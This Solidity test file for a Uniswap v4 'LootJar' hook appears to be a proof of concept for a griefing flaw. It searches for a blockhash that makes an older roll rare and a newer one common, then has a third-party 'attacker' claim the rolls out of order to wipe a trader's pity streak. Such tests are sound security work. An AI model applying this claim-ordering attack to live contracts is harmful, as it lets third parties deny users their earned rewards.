// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import { LootJarTestBase } from "../LootJarTestBase.sol";
import { PoolId } from "@uniswap/v4-core/src/types/PoolId.sol";

contract ClaimOrderGriefTest is LootJarTestBase {
    function test_ThirdPartyCanResolveOlderEpicAfterNewerCommon() public {
        uint256 older = hook.nextCommitmentId();
        _swapUsdcForWeth(trader, 31_000_000, _userData(trader));
        uint256 newer = hook.nextCommitmentId();
        _swapUsdcForWeth(trader, 31_000_000, _userData(trader));
        (,, uint48 commitBlock, uint16 threshold, uint64 nonceOld,,,,) = hook.rollCommitments(older);
        (,,,, uint64 nonceNew,,,,) = hook.rollCommitments(newer);
        bytes32 chosen;
        for (uint256 candidate = 1;; ++candidate) {
            chosen = bytes32(candidate);
            uint256 oldRoll = uint256(keccak256(abi.encodePacked(chosen, trader, older, nonceOld, PoolId.unwrap(poolId)))) % 10_000;
            uint256 newRoll = uint256(keccak256(abi.encodePacked(chosen, trader, newer, nonceNew, PoolId.unwrap(poolId)))) % 10_000;
            if (oldRoll >= threshold && oldRoll < 9_990 && newRoll < 7_500) break;
        }
        vm.roll(uint256(commitBlock) + 1);
        vm.setBlockhash(commitBlock, chosen);
        vm.prank(attacker);
        hook.claimRoll(newer);
        (,, uint16 pityBefore,) = hook.userStreaks(trader);
        assertGt(pityBefore, 0);
        vm.prank(attacker);
        hook.claimRoll(older);
        (,, uint16 pityAfter,) = hook.userStreaks(trader);
        assertEq(pityAfter, 0);
    }
}
